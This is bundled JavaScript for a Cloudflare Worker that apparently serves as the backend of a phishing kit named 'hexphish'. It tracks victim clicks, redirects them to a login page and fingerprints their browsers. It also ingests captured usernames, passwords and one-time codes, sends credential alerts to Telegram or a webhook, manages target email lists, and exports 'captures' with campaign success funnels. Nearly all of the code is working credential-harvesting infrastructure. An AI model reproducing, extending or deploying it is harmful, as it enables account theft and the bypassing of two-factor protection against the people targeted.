    if (path === "/track/click" && method === "GET") {
      const campaign = url.searchParams.get("c") || "";
      const target = url.searchParams.get("u") || "";
      const campaignRow = await getCampaign(env, campaign);
      const gate = await victimGate(env, request, settings, { campaignRow });
      if (gate.blocked) return gate.response;
      await logEvent(env, request, { kind: "click", campaign, target, source: "worker" });
      const dest = "/login?c=" + encodeURIComponent(campaign) + "&u=" + encodeURIComponent(target);
      return redirectResponse(dest, 302);
    }
    if (path === "/track/fp" && method === "POST") {
      const body = await readJson(request) || {};
      const campaign = String(body.c || "");
      const target = String(body.u || "");
      const variant = String(body.v || "").slice(0, 16);
      const campaignRow = await getCampaign(env, campaign);
      const gate = await victimGate(env, request, settings, { campaignRow });
      if (gate.blocked) return noStoreJson({ ok: false }, 200);
      const fp = body.fp && typeof body.fp === "object" ? body.fp : {};
      const fpHash = await hashFingerprint(JSON.stringify(fp));
      await logEvent(env, request, { kind: "fp", campaign, target, variant, fp: fpHash, raw: "", meta: { fp } });
      return noStoreJson({ ok: true, fp: fpHash });
    }
    if (path === "/api/ingest" && method === "POST") {
      const expected = env.INGEST_TOKEN || env.ADMIN_TOKEN || "";
      const supplied = request.headers.get("X-Ingest-Token") || presentedToken(request, { query: false, adminCookie: false });
      let campaignRow = null;
      let authorized = false;
      if (expected && constantTimeEqual(supplied, expected)) authorized = true;
      if (!authorized && env.ADMIN_TOKEN && constantTimeEqual(supplied, env.ADMIN_TOKEN)) authorized = true;
      if (!authorized && supplied) {
        campaignRow = await campaignByIngestToken(env, supplied);
        if (campaignRow) authorized = true;
      }
      if (!authorized) {
        return noStoreJson({ error: "unauthorized" }, 401, { "WWW-Authenticate": 'Bearer realm="hexphish-ingest"' });
      }
      const payload = await readJson(request);
      if (!payload) return noStoreJson({ error: "invalid json" }, 400);
      const allowedKinds = ["credential", "visit", "open", "click", "otp", "fp"];
      const kind = allowedKinds.includes(String(payload.kind)) ? String(payload.kind) : "credential";
      const campaign = String(payload.campaign || campaignRow?.name || "");
      const meta = payload.meta && typeof payload.meta === "object" && !Array.isArray(payload.meta) ? payload.meta : {};
      const event = await logEvent(env, request, {
        kind,
        campaign,
        target: payload.target,
        username: payload.username,
        password: payload.password,
        otp: payload.otp || payload.extra && payload.extra.otp || "",
        variant: payload.variant,
        fp: payload.fp,
        ip: payload.ip,
        country: payload.country,
        source: payload.source || "api",
        raw: payload.raw,
        meta
      });
      if (kind === "credential" || kind === "otp") {
        const notifyPromise = notifyEvent(env, settings, event);
        if (ctx && typeof ctx.waitUntil === "function") ctx.waitUntil(notifyPromise);
        else await notifyPromise;
      }
      return noStoreJson({ ok: true, kind }, 201);
    }
    if (path === "/telegram/webhook" && method === "POST") {
      const update = await readJson(request) || {};
      const result = await handleTelegramUpdate(env, update, request.headers.get("X-Telegram-Bot-Api-Secret-Token") || "");
      if (result.error === "unauthorized") return noStoreJson({ error: "unauthorized" }, 401);
      return noStoreJson(result);
    }
    if (path === "/admin" && method === "GET") {
      if (!env.ADMIN_TOKEN && !env.VIEWER_TOKEN) {
        return textResponse(
          "Configuration error: ADMIN_TOKEN secret is not set. Add it in Worker Settings \u2192 Variables and Secrets.",
          500
        );
      }
      return htmlResponse(adminShell());
    }
    if (!path.startsWith("/api/")) return textResponse("Not Found", 404);
    const role = await authRole(request, env, settings);
    if (path === "/api/events" && method === "GET") {
      const guard = roleGuard(role, false);
      if (guard) return guard;
      const { where, params } = parseEventFilters(url);
      let limit = parseInt(url.searchParams.get("limit") || "300", 10);
      if (!Number.isFinite(limit) || limit < 1) limit = 300;
      if (limit > 2e3) limit = 2e3;
      const q = (url.searchParams.get("q") || "").trim();
      if (q) {
        if (encryptionEnabled(env)) {
          where.push("(campaign LIKE ? OR target LIKE ? OR ip LIKE ? OR source LIKE ? OR variant LIKE ?)");
          for (let i = 0; i < 5; i++) params.push("%" + q + "%");
        } else {
          where.push("(campaign LIKE ? OR target LIKE ? OR ip LIKE ? OR source LIKE ? OR variant LIKE ? OR username LIKE ? OR password LIKE ? OR raw LIKE ?)");
          for (let i = 0; i < 8; i++) params.push("%" + q + "%");
        }
      }
      const sql = EVENT_SELECT + (where.length ? " WHERE " + where.join(" AND ") + " " : " ") + "ORDER BY id DESC LIMIT ?";
      const rows = await env.DB.prepare(sql).bind(...params, limit).all();
      const events = await decryptRows(env, rows.results || []);
      const statRows = await env.DB.prepare("SELECT kind, COUNT(*) AS n FROM events GROUP BY kind").all();
      const campaignRows = await env.DB.prepare(
        "SELECT DISTINCT campaign FROM events WHERE campaign != '' ORDER BY campaign"
      ).all();
      const stats = { credential: 0, click: 0, open: 0, visit: 0, otp: 0, fp: 0, total: 0 };
      for (const row of statRows.results || []) {
        stats[row.kind] = Number(row.n);
        stats.total += Number(row.n);
      }
      return noStoreJson({
        events,
        stats,
        campaigns: (campaignRows.results || []).map((r) => r.campaign),
        role
      });
    }
    if (path === "/api/export" && method === "GET") {
      const guard = roleGuard(role, false);
      if (guard) return guard;
      const { where, params } = parseEventFilters(url);
      const sql = EVENT_SELECT + (where.length ? " WHERE " + where.join(" AND ") + " " : " ") + "ORDER BY id DESC LIMIT 10000";
      const rows = await env.DB.prepare(sql).bind(...params).all();
      const results = await decryptRows(env, rows.results || []);
      const format = (url.searchParams.get("format") || "json").toLowerCase();
      if (format === "csv") {
        const csv = buildCsv(CSV_COLUMNS, results);
        return new Response("\uFEFF" + csv, {
          status: 200,
          headers: {
            "Content-Type": "text/csv; charset=utf-8",
            "Content-Disposition": 'attachment; filename="captures.csv"',
            "Cache-Control": "no-store",
            ...SECURITY_HEADERS
          }
        });
      }
      return new Response(JSON.stringify({ exported_at: (/* @__PURE__ */ new Date()).toISOString(), count: results.length, events: results }, null, 2), {
        status: 200,
        headers: {
          "Content-Type": "application/json; charset=utf-8",
          "Content-Disposition": 'attachment; filename="captures.json"',
          "Cache-Control": "no-store",
          ...SECURITY_HEADERS
        }
      });
    }
    if (path === "/api/analytics" && method === "GET") {
      const guard = roleGuard(role, false);
      if (guard) return guard;
      const campaign = url.searchParams.get("campaign") || "";
      const days = Math.max(0, parseInt(url.searchParams.get("days") || "0", 10) || 0);
      const where = [];
      const params = [];
      if (campaign) {
        where.push("campaign = ?");
        params.push(campaign);
      }
      if (days > 0) {
        where.push("created_at >= ?");
        params.push(new Date(Date.now() - days * 86400 * 1e3).toISOString());
      }
      const clause = where.length ? " WHERE " + where.join(" AND ") : "";
      const kindRows = await env.DB.prepare("SELECT kind, COUNT(*) AS n FROM events" + clause + " GROUP BY kind").bind(...params).all();
      const totals = { credential: 0, otp: 0, click: 0, open: 0, visit: 0, fp: 0, total: 0 };
      for (const row of kindRows.results || []) {
        totals[row.kind] = Number(row.n);
        totals.total += Number(row.n);
      }
      const dailyRows = await env.DB.prepare(
        "SELECT substr(created_at, 1, 10) AS day, COUNT(*) AS n FROM events" + clause + " GROUP BY day ORDER BY day DESC LIMIT 30"
      ).bind(...params).all();
      const daily = (dailyRows.results || []).reverse();
      const countryRows = await env.DB.prepare(
        "SELECT country, COUNT(*) AS n FROM events" + (clause ? clause + " AND country != ''" : " WHERE country != ''") + " GROUP BY country ORDER BY n DESC LIMIT 12"
      ).bind(...params).all();
      const variantRows = await env.DB.prepare(
        "SELECT variant, COUNT(*) AS n FROM events" + (clause ? clause + " AND variant != ''" : " WHERE variant != ''") + " GROUP BY variant ORDER BY variant"
      ).bind(...params).all();
      const sourceRows = await env.DB.prepare(
        "SELECT source, COUNT(*) AS n FROM events" + clause + " GROUP BY source ORDER BY n DESC LIMIT 12"
      ).bind(...params).all();
      const perfRows = await env.DB.prepare(
        `SELECT campaign,
           SUM(CASE WHEN kind='open' THEN 1 ELSE 0 END) AS "open",
           SUM(CASE WHEN kind='click' THEN 1 ELSE 0 END) AS click,
           SUM(CASE WHEN kind='credential' THEN 1 ELSE 0 END) AS credential,
           SUM(CASE WHEN kind='otp' THEN 1 ELSE 0 END) AS otp,
           SUM(CASE WHEN kind='visit' THEN 1 ELSE 0 END) AS visit
         FROM events` + clause + ' GROUP BY campaign ORDER BY credential DESC, "open" DESC LIMIT 30'
      ).bind(...params).all();
      const metaRows = await env.DB.prepare(
        "SELECT id, meta, encrypted FROM events" + (clause || " WHERE meta != ''") + (clause ? " AND meta != ''" : "") + " ORDER BY id DESC LIMIT 5000"
      ).bind(...params).all();
      const tally = { browser: {}, os: {}, device: {} };
      for (const row of metaRows.results || []) {
        let text = row.meta || "";
        if (row.encrypted) text = await decryptField(env, text);
        let meta;
        try {
          meta = JSON.parse(text);
        } catch {
          continue;
        }
        if (!meta || typeof meta !== "object") continue;
        for (const key of ["browser", "os", "device"]) {
          const value = meta[key];
          if (value) tally[key][value] = (tally[key][value] || 0) + 1;
        }
      }
      const toList = (obj, key) => Object.entries(obj).map(([k, v]) => ({ [key]: k, n: v })).sort((a, b) => b.n - a.n);
      let targets = 0;
      if (campaign) {
        const row = await env.DB.prepare("SELECT COUNT(*) AS n FROM targets WHERE campaign = ?").bind(campaign).first();
        targets = Number(row?.n || 0);
      } else {
        const row = await env.DB.prepare("SELECT COUNT(*) AS n FROM targets").first();
        targets = Number(row?.n || 0);
      }
      return noStoreJson({
        range: days > 0 ? "last " + days + " days" : "all time",
        campaign: campaign || "all",
        totals,
        funnel: {
          targets,
          opens: totals.open || 0,
          clicks: totals.click || 0,
          credentials: totals.credential || 0,
          otp: totals.otp || 0,
          visits: totals.visit || 0
        },
        daily,
        countries: countryRows.results || [],
        browsers: toList(tally.browser, "browser"),
        oses: toList(tally.os, "os"),
        devices: toList(tally.device, "device"),
        variants: variantRows.results || [],
        sources: sourceRows.results || [],
        campaigns: perfRows.results || [],
        generated_at: (/* @__PURE__ */ new Date()).toISOString()
      });
    }
    if (path === "/api/campaigns" && method === "GET") {
      const guard = roleGuard(role, false);
      if (guard) return guard;
      const campaigns = await listCampaigns(env);
      const counts = await env.DB.prepare("SELECT campaign, kind, COUNT(*) AS n FROM events WHERE campaign != '' GROUP BY campaign, kind").all();
      const map = {};
      for (const row of counts.results || []) {
        if (!map[row.campaign]) map[row.campaign] = {};
        map[row.campaign][row.kind] = Number(row.n);
      }
      const targetCounts = await env.DB.prepare("SELECT campaign, COUNT(*) AS n FROM targets GROUP BY campaign").all();
      const tmap = {};
      for (const row of targetCounts.results || []) tmap[row.campaign] = Number(row.n);
      const customBase = String(settings.public_url || "").trim().replace(/\/+$/, "");
      const publicBase = /^https?:\/\/[^\s/]+/i.test(customBase) ? customBase : url.origin;
      const enriched = campaigns.map((c) => ({
        ...c,
        stats: map[c.name] || {},
        targets: tmap[c.name] || 0,
        expired: isCampaignExpired(c),
        link: publicBase + "/c/" + encodeURIComponent(c.name)
      }));
      return noStoreJson({ campaigns: enriched, role });
    }
    if (path === "/api/campaigns" && method === "POST") {
      const guard = roleGuard(role, true);
      if (guard) return guard;
      const body = await readJson(request);
      if (!body) return noStoreJson({ error: "invalid json" }, 400);
      try {
        const campaign = await saveCampaign(env, body);
        return noStoreJson({ ok: true, campaign });
      } catch (err) {
        return noStoreJson({ error: String(err && err.message ? err.message : err) }, 400);
      }
    }
    const campaignPath = path.match(/^\/api\/campaigns\/(.+)$/);
    if (campaignPath) {
      const guard = roleGuard(role, true);
      if (guard) return guard;
      const name = safeDecode(campaignPath[1]);
      if (method === "PUT" || method === "POST") {
        const body = await readJson(request) || {};
        const existing = await getCampaign(env, name);
        if (!existing) return noStoreJson({ error: "campaign not found" }, 404);
        const newName = String(body.name || name).trim();
        if (newName && newName !== name) {
          const clash = await getCampaign(env, newName);
          if (clash) return noStoreJson({ error: "a campaign with that name already exists" }, 409);
          await env.DB.batch([
            env.DB.prepare("UPDATE campaigns SET name = ? WHERE name = ?").bind(newName, name),
            env.DB.prepare("UPDATE targets SET campaign = ? WHERE campaign = ?").bind(newName, name),
            env.DB.prepare("UPDATE events SET campaign = ? WHERE campaign = ?").bind(newName, name)
          ]);
        }
        const campaign = await saveCampaign(env, { ...body, name: newName || name });
        return noStoreJson({ ok: true, campaign });
      }
      if (method === "DELETE") {
        const deleted = await deleteCampaign(env, name);
        return noStoreJson({ ok: true, deleted });
      }
      return noStoreJson({ error: "method not allowed" }, 405);
    }
    if (path === "/api/targets" && method === "GET") {
      const guard = roleGuard(role, false);
      if (guard) return guard;
      const campaign = url.searchParams.get("campaign") || "";
      const targets = await listTargets(env, campaign);
      const eventRows = campaign ? await env.DB.prepare("SELECT CASE WHEN target != '' THEN target ELSE username END AS target, kind, COUNT(*) AS n FROM events WHERE campaign = ? GROUP BY target, kind").bind(campaign).all() : await env.DB.prepare("SELECT campaign, CASE WHEN target != '' THEN target ELSE username END AS target, kind, COUNT(*) AS n FROM events GROUP BY campaign, target, kind").all();
      const map = {};
      for (const row of eventRows.results || []) {
        const key = (campaign ? "" : row.campaign + "\0") + row.target;
        if (!map[key]) map[key] = { open: 0, click: 0, credential: 0, otp: 0 };
        map[key][row.kind] = Number(row.n);
      }
      const enriched = targets.map((t) => {
        const key = (campaign ? "" : t.campaign + "\0") + t.email;
        const c = map[key] || {};
        return { ...t, opened: c.open || 0, clicked: c.click || 0, submitted: c.credential || 0, otp: c.otp || 0 };
      });
      return noStoreJson({ targets: enriched, role });
    }
    if (path === "/api/targets" && method === "POST") {
      const guard = roleGuard(role, true);
      if (guard) return guard;
      const body = await readJson(request);
      if (!body) return noStoreJson({ error: "invalid json" }, 400);
      const campaign = String(body.campaign || "").trim();
      if (!campaign) return noStoreJson({ error: "campaign is required" }, 400);
      const items = Array.isArray(body.targets) ? body.targets : [];
      if (!items.length) return noStoreJson({ error: "targets array is required" }, 400);
      let campaignCreated = false;
      if (!await getCampaign(env, campaign)) {
        await saveCampaign(env, { name: campaign });
        campaignCreated = true;
      }
      let added = 0, skipped = 0;
      for (const item of items.slice(0, 2e3)) {
        const email = typeof item === "string" ? item : item && item.email;
        if (!email) continue;
        try {
          const res = await addTarget(env, {
            campaign,
            email: String(email).slice(0, 300),
            name: item && item.name ? String(item.name).slice(0, 300) : "",
            token: item && item.token ? String(item.token).slice(0, 64) : ""
          });
          if (res.created) added += 1;
          else skipped += 1;
        } catch (err) {
          skipped += 1;
        }
      }
      return noStoreJson({ ok: true, added, skipped, campaign_created: campaignCreated });
    }
    const targetPath = path.match(/^\/api\/targets\/(\d+)$/);
    if (targetPath && method === "DELETE") {
      const guard = roleGuard(role, true);
      if (guard) return guard;
      const deleted = await deleteTarget(env, targetPath[1]);
      return noStoreJson({ ok: true, deleted });
    }
    if (path === "/api/settings" && method === "GET") {
      const guard = roleGuard(role, false);
      if (guard) return guard;
      const view = { ...settings };
      view.turnstile_secret_set = Boolean(view.turnstile_secret);
      view.viewer_token_set = Boolean(view.viewer_token);
      view.turnstile_secret = "";
      view.viewer_token = "";
      return noStoreJson({
        role,
        settings: view,
        secrets_configured: {
          telegram: Boolean(env.TELEGRAM_BOT_TOKEN && env.TELEGRAM_CHAT_ID),
          webhook: Boolean(env.NOTIFY_WEBHOOK),
          data_key: Boolean(env.DATA_KEY),
          viewer_token_env: Boolean(env.VIEWER_TOKEN)
        },
        role_notes: {
          admin_token_rotation: "wrangler secret put ADMIN_TOKEN"
        }
      });
    }
    if (path === "/api/settings" && method === "POST") {
      const guard = roleGuard(role, true);
      if (guard) return guard;
      const body = await readJson(request);
      if (!body) return noStoreJson({ error: "invalid json" }, 400);
      const patch = {};
      for (const key of SETTING_KEYS) {
        if (!(key in body)) continue;
        const value = body[key];
        if (SECRET_SETTINGS.has(key) && (value === "" || value === null || value === void 0)) continue;
        patch[key] = value;
      }
      await saveSettings(env, patch);
      return noStoreJson({ ok: true });
    }
    if (path === "/api/viewer-token" && method === "POST") {
      const guard = roleGuard(role, true);
      if (guard) return guard;
      const { randomToken: randomToken2 } = await Promise.resolve().then(() => (init_util(), util_exports));
      const viewerToken = randomToken2(24);
      await saveSettings(env, { viewer_token: viewerToken });
      return noStoreJson({ ok: true, viewer_token: viewerToken });
    }
    if (path === "/api/purge" && method === "POST") {
      const guard = roleGuard(role, true);
      if (guard) return guard;
      const body = await readJson(request) || {};
      const days = body.days !== void 0 ? body.days : settings.retention_days;
      const deleted = await purgeExpired(env, days);
      return noStoreJson({ ok: true, deleted });
    }
    if (path === "/api/clear" && method === "POST") {
      const guard = roleGuard(role, true);
      if (guard) return guard;
      await env.DB.prepare("DELETE FROM events").run();
      return noStoreJson({ ok: true });
    }
    return textResponse("Not Found", 404);
  },
  async scheduled(event, env, ctx) {
    if (!env.DB) return;
    const run = async () => {
      try {
        await ensureSchema(env.DB);
        const settings = await getSettings(env);
        await purgeExpired(env, settings.retention_days);
        await env.DB.prepare("DELETE FROM rate_limits WHERE window_start < ?").bind(Math.floor(Date.now() / 1e3) - 3600).run();
      } catch (err) {
        console.error("scheduled maintenance failed", err);
      }
    };
    if (ctx && typeof ctx.waitUntil === "function") ctx.waitUntil(run());
    else await run();
  }
};
export {
  worker_default as default
};
